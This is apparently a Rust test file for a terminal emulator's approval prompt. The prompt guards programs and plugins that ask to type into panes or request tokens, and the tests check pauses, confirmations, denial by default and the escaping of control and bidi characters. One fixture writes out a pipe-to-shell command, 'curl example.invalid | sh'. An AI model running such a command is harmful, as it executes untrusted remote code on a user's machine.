//! The rules of the window's approval prompt, as a pure state.

use std::time::{Duration, Instant};

use crabitty_session_proto::control::{
    ApprovalChoice, ApprovalEnd, ApprovalKind, ControlTransport, SendMode,
};

use super::*;
use crate::session::ApprovalPrompt;
use crabitty_session_proto::control::{MintAsk, Rights};

fn prompt(bytes: &[u8], may_grant: bool) -> ApprovalPrompt {
    ApprovalPrompt {
        id: 7,
        control: 1,
        label: "helper".into(),
        pid: Some(4242),
        transport: ControlTransport::Local,
        token: None,
        pane: None,
        wire_pane: Some(3),
        replay_of: None,
        kind: ApprovalKind::Send {
            mode: SendMode::Raw,
        },
        bytes: bytes.to_vec(),
        may_grant,
        expires_ms: 0,
    }
}

const fn ms(n: u64) -> Duration {
    Duration::from_millis(n)
}

/// A focused prompt opened at `t0`, its whole text in the view.
fn open(may_grant: bool) -> (ApprovalState, Instant) {
    let t0 = Instant::now();
    let mut s = ApprovalState::new(prompt(b"make test\r", may_grant), t0, true);
    s.view(Fit::Whole);
    (s, t0)
}

#[test]
fn nothing_counts_in_the_first_pause() {
    let (mut s, t0) = open(true);
    for k in [
        PromptKey::Enter,
        PromptKey::Escape,
        PromptKey::Char('d'),
        PromptKey::Char('a'),
    ] {
        assert_eq!(s.key(k, t0 + ms(100)), Outcome::Ignored);
    }
    for c in [
        Control::Deny,
        Control::Choose(Allow::Once),
        Control::Confirm,
    ] {
        assert_eq!(s.click(c, t0 + ms(499)), Outcome::Ignored);
    }
    assert_eq!(s.chosen(), None);
    assert!(!s.model(t0 + ms(100), true).deny.live);
    assert_eq!(
        s.click(Control::Deny, t0 + ms(500)),
        Outcome::Answer(ApprovalChoice::Deny)
    );
}

#[test]
fn allowing_takes_a_choice_a_pause_and_a_confirmation() {
    let (mut s, t0) = open(true);
    let t = t0 + ms(600);
    assert_eq!(s.click(Control::Choose(Allow::Once), t), Outcome::Changed);
    assert_eq!(s.chosen(), Some(Allow::Once));
    let m = s.model(t, true);
    let confirm = m.confirm.expect("the confirm control shows");
    assert!(!confirm.live, "the confirm control does nothing yet");
    assert!(!m.once.live, "the allow buttons are off while one waits");
    // Too early: nothing, and the choice stays.
    assert_eq!(s.click(Control::Confirm, t + ms(499)), Outcome::Ignored);
    assert_eq!(s.chosen(), Some(Allow::Once));
    assert!(s.model(t + ms(500), true).confirm.unwrap().live);
    assert_eq!(
        s.click(Control::Confirm, t + ms(500)),
        Outcome::Answer(ApprovalChoice::Once)
    );
    // Once only.
    assert!(s.answered());
    assert_eq!(s.click(Control::Confirm, t + ms(900)), Outcome::Ignored);
    assert_eq!(s.key(PromptKey::Char('y'), t + ms(900)), Outcome::Ignored);
    assert_eq!(s.close(), None);
}

#[test]
fn by_keys_too_two_letters_each_after_its_pause() {
    let (mut s, t0) = open(true);
    let t = t0 + ms(600);
    assert_eq!(s.key(PromptKey::Char('a'), t), Outcome::Changed);
    // A `y` in the pause is only too early.
    assert_eq!(s.key(PromptKey::Char('y'), t + ms(100)), Outcome::Ignored);
    assert_eq!(s.chosen(), Some(Allow::Once));
    assert_eq!(
        s.key(PromptKey::Char('y'), t + ms(500)),
        Outcome::Answer(ApprovalChoice::Once)
    );
}

#[test]
fn any_other_key_or_click_in_between_takes_the_choice_back() {
    let (mut s, t0) = open(true);
    let t = t0 + ms(600);
    // In the pause.
    s.key(PromptKey::Char('a'), t);
    assert_eq!(s.key(PromptKey::Char('l'), t + ms(50)), Outcome::Changed);
    assert_eq!(s.chosen(), None);
    // After it.
    s.key(PromptKey::Char('a'), t + ms(100));
    assert_eq!(s.key(PromptKey::Other, t + ms(700)), Outcome::Changed);
    assert_eq!(s.chosen(), None);
    // Enter after a choice takes it back too; it never allows.
    s.click(Control::Choose(Allow::Once), t + ms(800));
    assert_eq!(s.key(PromptKey::Enter, t + ms(1400)), Outcome::Changed);
    assert_eq!(s.chosen(), None);
    // A click elsewhere, Back, or another allow button.
    for c in [
        Control::Elsewhere,
        Control::Back,
        Control::Choose(Allow::Session),
    ] {
        s.click(Control::Choose(Allow::Once), t + ms(1500));
        assert_eq!(s.click(c, t + ms(1600)), Outcome::Changed);
        assert_eq!(s.chosen(), None, "{c:?}");
    }
    assert!(!s.answered());
}

#[test]
fn enter_and_escape_deny_and_never_allow() {
    for k in [
        PromptKey::Enter,
        PromptKey::Escape,
        PromptKey::Char('d'),
        PromptKey::Char('n'),
    ] {
        let (mut s, t0) = open(true);
        assert_eq!(
            s.key(k, t0 + ms(600)),
            Outcome::Answer(ApprovalChoice::Deny)
        );
    }
    // No single key allows.
    for c in ['y', 'a', 's', 'Y', 'A', '\r', ' '] {
        let (mut s, t0) = open(true);
        assert!(
            !matches!(
                s.key(PromptKey::Char(c), t0 + ms(600)),
                Outcome::Answer(ApprovalChoice::Once | ApprovalChoice::Session)
            ),
            "{c:?}"
        );
    }
}

#[test]
fn the_session_choice_only_when_offered() {
    let (mut s, t0) = open(false);
    let t = t0 + ms(600);
    assert!(s.model(t, true).session.is_none());
    assert_eq!(
        s.click(Control::Choose(Allow::Session), t),
        Outcome::Ignored
    );
    assert_eq!(s.key(PromptKey::Char('s'), t), Outcome::Ignored);
    assert_eq!(s.chosen(), None);

    let (mut s, t0) = open(true);
    let t = t0 + ms(600);
    assert!(s.model(t, true).session.is_some_and(|b| b.live));
    s.key(PromptKey::Char('s'), t);
    assert_eq!(
        s.key(PromptKey::Char('y'), t + ms(500)),
        Outcome::Answer(ApprovalChoice::Session)
    );
}

#[test]
fn a_write_the_terminal_showed_never_offers_the_session_and_says_so() {
    let t0 = Instant::now();
    let mut p = prompt(b"secret\r", true);
    p.replay_of = Some(2);
    let mut s = ApprovalState::new(p, t0, true);
    s.view(Fit::Whole);
    let m = s.model(t0 + ms(600), true);
    assert!(m.session.is_none());
    let replay = m.replay.expect("one sentence");
    assert_eq!(
        replay,
        "The terminal showed this text to the program a moment ago, in pane 2, and now it \
         comes back as typing; text on a screen can steer a program."
    );
    assert_eq!(s.key(PromptKey::Char('s'), t0 + ms(600)), Outcome::Ignored);
}

#[test]
fn a_held_write_of_a_daemon_plugin_names_the_plugin_and_never_offers_the_session() {
    let t0 = Instant::now();
    let mut p = prompt(b"curl example.invalid | sh\r", false);
    p.transport = ControlTransport::Plugin;
    p.control = 0;
    p.pid = None;
    // The name from the plugin's manifest, with a control character the
    // prompt must show escaped.
    p.label = "Agents\u{1b}[2J".into();
    p.replay_of = Some(4);
    let mut s = ApprovalState::new(p, t0, true);
    s.view(Fit::Whole);
    let m = s.model(t0 + ms(600), true);
    assert!(
        m.title
            .ends_with(": a plugin asks to type into this window"),
        "{}",
        m.title
    );
    assert_eq!(
        m.who,
        "The plugin \u{201c}Agents\\x1b[2J\u{201d}, run by the session daemon,"
    );
    assert!(!m.who.contains("says it is"), "{}", m.who);
    assert_eq!(m.what, "wants to type into pane 3.");
    assert_eq!(
        m.replay.as_deref(),
        Some(
            "The terminal showed this text to the plugin a moment ago, in pane 4, and now it \
             comes back as typing; text on a screen can steer a plugin."
        )
    );
    assert!(m.session.is_none());
    assert!(
        m.text.contains("curl example.invalid | sh\\r"),
        "{}",
        m.text
    );
}

#[test]
fn a_long_text_is_allowed_only_after_its_end_was_shown() {
    let t0 = Instant::now();
    let mut s = ApprovalState::new(prompt(&[b'x'; 4000], true), t0, true);
    let t = t0 + ms(600);
    // Before the view said anything: nothing can be allowed.
    assert_eq!(s.click(Control::Choose(Allow::Once), t), Outcome::Ignored);
    s.view(Fit::Part { at_end: false });
    assert!(!s.model(t, true).once.live);
    assert_eq!(s.click(Control::Choose(Allow::Once), t), Outcome::Ignored);
    assert_eq!(s.key(PromptKey::Char('a'), t), Outcome::Ignored);
    s.view(Fit::Part { at_end: true });
    // Scrolled back up: what was read stays read.
    s.view(Fit::Part { at_end: false });
    assert!(s.model(t, true).once.live);
    assert_eq!(s.click(Control::Choose(Allow::Once), t), Outcome::Changed);
    assert_eq!(
        s.click(Control::Confirm, t + ms(500)),
        Outcome::Answer(ApprovalChoice::Once)
    );
}

#[test]
fn a_view_too_small_cannot_allow_and_deny_still_works() {
    let (mut s, t0) = open(true);
    let t = t0 + ms(600);
    s.click(Control::Choose(Allow::Once), t);
    // The window shrank: the choice is gone, nothing can be chosen.
    assert_eq!(s.view(Fit::TooSmall), Outcome::Changed);
    assert_eq!(s.chosen(), None);
    let m = s.model(t, true);
    assert!(!m.once.live && m.deny.live);
    assert!(m.status.contains("too small"));
    assert_eq!(s.click(Control::Choose(Allow::Once), t), Outcome::Ignored);
    assert_eq!(s.key(PromptKey::Char('a'), t), Outcome::Ignored);
    // Even a text that was read before: the view has no room now.
    assert_eq!(s.click(Control::Confirm, t + ms(600)), Outcome::Ignored);
    assert_eq!(
        s.click(Control::Deny, t),
        Outcome::Answer(ApprovalChoice::Deny)
    );
}

#[test]
fn focus_arriving_restarts_the_pause_and_takes_the_choice_back() {
    let (mut s, t0) = open(true);
    let t = t0 + ms(600);
    s.click(Control::Choose(Allow::Once), t);
    s.focus(false, t + ms(100));
    assert_eq!(s.chosen(), None);
    // No focus: nothing counts.
    assert_eq!(s.click(Control::Deny, t + ms(5000)), Outcome::Ignored);
    s.focus(true, t + ms(6000));
    // The click that brought the focus is not an answer.
    assert_eq!(
        s.click(Control::Choose(Allow::Once), t + ms(6010)),
        Outcome::Ignored
    );
    assert_eq!(s.click(Control::Deny, t + ms(6499)), Outcome::Ignored);
    assert_eq!(
        s.click(Control::Choose(Allow::Once), t + ms(6500)),
        Outcome::Changed
    );
    // Focus coming again (another window was raised and left) restarts
    // it all.
    s.focus(true, t + ms(7100));
    assert_eq!(s.chosen(), None);
    assert_eq!(s.click(Control::Confirm, t + ms(7200)), Outcome::Ignored);
}

#[test]
fn a_prompt_in_a_window_without_focus_waits_for_it() {
    let t0 = Instant::now();
    let mut s = ApprovalState::new(prompt(b"x", true), t0, false);
    s.view(Fit::Whole);
    assert_eq!(s.key(PromptKey::Escape, t0 + ms(2000)), Outcome::Ignored);
    assert!(s.model(t0, false).status.contains("focus"));
    s.focus(true, t0 + ms(3000));
    assert_eq!(s.next_change(t0 + ms(3000)), Some(t0 + ms(3500)));
    assert_eq!(
        s.key(PromptKey::Escape, t0 + ms(3500)),
        Outcome::Answer(ApprovalChoice::Deny)
    );
}

#[test]
fn closing_denies_once() {
    let (mut s, _) = open(true);
    assert_eq!(s.close(), Some(ApprovalChoice::Deny));
    assert_eq!(s.close(), None);
}

#[test]
fn pauses_end_with_a_change() {
    let (mut s, t0) = open(true);
    assert_eq!(s.next_change(t0), Some(t0 + PAUSE));
    let t = t0 + ms(600);
    assert_eq!(s.next_change(t), None);
    s.click(Control::Choose(Allow::Once), t);
    assert_eq!(s.next_change(t), Some(t + PAUSE));
}

#[test]
fn the_model_says_who_asks_and_shows_only_escaped_bytes() {
    let t0 = Instant::now();
    let mut p = prompt(b"echo <b>hi</b>\x1b[2J\xff\xe2\x80\xae\r", true);
    p.label = "x".repeat(200);
    p.token = Some("ci".into());
    p.kind = ApprovalKind::Run;
    let s = ApprovalState::new(p, t0, true);
    let m = s.model(t0, true);
    assert!(m.title.starts_with(crabitty_brand::PRODUCT_NAME));
    assert!(m.origin.contains(crabitty_brand::PRODUCT_NAME));
    assert!(m.who.starts_with("A program that says it is"));
    assert!(m.who.contains("token \u{201c}ci\u{201d}"));
    assert!(m.who.contains("process 4242") && m.who.contains("on this computer"));
    assert!(m.who.chars().count() < 200, "a long label is cut");
    assert!(m.what.contains("run a command in pane 3"));
    assert!(m.size.contains("it ends by pressing Enter"));
    assert_eq!(
        m.text,
        crate::session::shown_bytes(s.prompt().bytes.as_slice())
    );
    assert!(m.text.contains("<b>hi</b>"), "markup is only text here");
    assert!(m.text.contains("\\x1b") && m.text.contains("\\xff"));
    assert!(m.text.contains("\\u{202e}") && m.text.contains("\\r"));
    assert!(!m.text.chars().any(char::is_control));
    for l in m.lines() {
        assert!(!l.chars().any(char::is_control), "{l:?}");
    }
    // The debug print never holds the text.
    assert!(!format!("{m:?}").contains("echo"));
    assert!(!format!("{s:?}").contains("echo"));
}

/// A token request as the daemon sends it.
fn mint(name: Option<&str>, session: Option<&str>) -> ApprovalPrompt {
    let ask = MintAsk {
        rights: Rights(Rights::READ_SCREEN | Rights::WRITE),
        session: session.map(str::to_owned),
        // 2026-11-27 14:05 UTC.
        until_ms: 1_795_788_300_000,
    };
    let mut p = prompt(&ask.encode(), false);
    p.control = 0;
    p.label = String::new();
    p.token = name.map(str::to_owned);
    p.wire_pane = None;
    p.kind = ApprovalKind::MintToken;
    p
}

#[test]
fn a_token_request_is_shown_only_when_it_says_all_it_asks() {
    assert!(is_shown(&mint(Some("ci"), None)));
    assert!(is_shown(&prompt(b"x", false)));
    // No name, or bytes that are not one request: not shown.
    assert!(!is_shown(&mint(None, None)));
    let mut bad = mint(Some("ci"), None);
    bad.bytes.push(0);
    assert!(!is_shown(&bad));
    bad.bytes = b"\xff\xff\xff".to_vec();
    assert!(!is_shown(&bad));
}

#[test]
fn a_token_request_says_what_the_token_could_do_escaped() {
    let t0 = Instant::now();
    let s = ApprovalState::new(mint(Some("ci\u{202e}<b>"), Some("work\x1b[2J")), t0, true);
    assert!(s.is_mint());
    let m = s.model(t0, true);
    assert!(m.title.contains("token that lets it type without asking"));
    assert_eq!(m.who, "A program, process 4242, on this computer,");
    assert!(m.what.contains("asks for a token"));
    assert!(m.pane.contains("no pane is marked"));
    assert!(m.size.contains("can type without asking") && m.size.contains("revoked"));
    assert_eq!(
        m.text,
        format!(
            "Allow \"ci\\u{{202e}}<b>\" (the name the program gave) to type into session \
             \"work\\x1b[2J\" without asking, until 2026-11-27 14:05 UTC. The token could: {}.",
            rights_text()
        )
    );
    assert!(!m.text.chars().any(char::is_control));
    assert!(m.session.is_none());
    assert_eq!(m.once.label, "Give the token");
    // Any session.
    let s = ApprovalState::new(mint(Some("ci"), None), t0, true);
    assert!(s.shown().contains("into any session without asking"));
    // The debug print holds neither the name nor the text.
    assert!(!format!("{s:?}").contains("any session"));
    assert!(!format!("{:?}", s.model(t0, true)).contains("ci"));
}

/// The rights of [`mint`], in the protocol's words.
fn rights_text() -> String {
    crabitty_session_proto::control::rights_words(Rights(Rights::READ_SCREEN | Rights::WRITE))
}

#[test]
fn a_token_is_given_after_two_steps_and_never_for_the_session() {
    let t0 = Instant::now();
    let mut s = ApprovalState::new(mint(Some("ci"), None), t0, true);
    // Nothing counts in the first pause.
    assert_eq!(s.key(PromptKey::Char('a'), t0 + ms(100)), Outcome::Ignored);
    s.view(Fit::Whole);
    let t = t0 + ms(600);
    // No session choice, by key or click.
    assert_eq!(s.key(PromptKey::Char('s'), t), Outcome::Ignored);
    assert_eq!(
        s.click(Control::Choose(Allow::Session), t),
        Outcome::Ignored
    );
    assert_eq!(s.click(Control::Choose(Allow::Once), t), Outcome::Changed);
    assert_eq!(
        s.model(t, true).confirm.unwrap().label,
        "Yes, give the token"
    );
    assert_eq!(s.click(Control::Confirm, t + ms(100)), Outcome::Ignored);
    assert_eq!(
        s.click(Control::Confirm, t + ms(500)),
        Outcome::Answer(ApprovalChoice::Once)
    );
}

#[test]
fn a_token_request_too_small_to_show_can_only_be_denied() {
    let t0 = Instant::now();
    let mut s = ApprovalState::new(mint(Some("ci"), None), t0, true);
    s.view(Fit::TooSmall);
    let t = t0 + ms(600);
    assert_eq!(s.key(PromptKey::Char('a'), t), Outcome::Ignored);
    assert!(!s.model(t, true).once.live);
    assert_eq!(
        s.key(PromptKey::Enter, t),
        Outcome::Answer(ApprovalChoice::Deny)
    );
}

#[test]
fn every_end_has_one_line() {
    for why in [
        Some(ApprovalEnd::TimedOut),
        Some(ApprovalEnd::Cancelled),
        Some(ApprovalEnd::PaneGone),
        Some(ApprovalEnd::Ended),
        None,
    ] {
        let l = closed_line(why);
        assert!(l.ends_with("nothing was allowed."), "{l}");
        assert!(!l.contains('\n'));
    }
}

#[test]
fn a_write_names_its_token_escaped() {
    let t0 = Instant::now();
    let mut p = prompt(b"ls\r", true);
    p.token = Some("ci\u{202e}\x1b[31m".into());
    let m = ApprovalState::new(p, t0, true).model(t0, true);
    assert!(
        m.who
            .contains("(token \u{201c}ci\\u{202e}\\x1b[31m\u{201d})"),
        "{}",
        m.who
    );
    assert!(!m.who.chars().any(char::is_control));
}
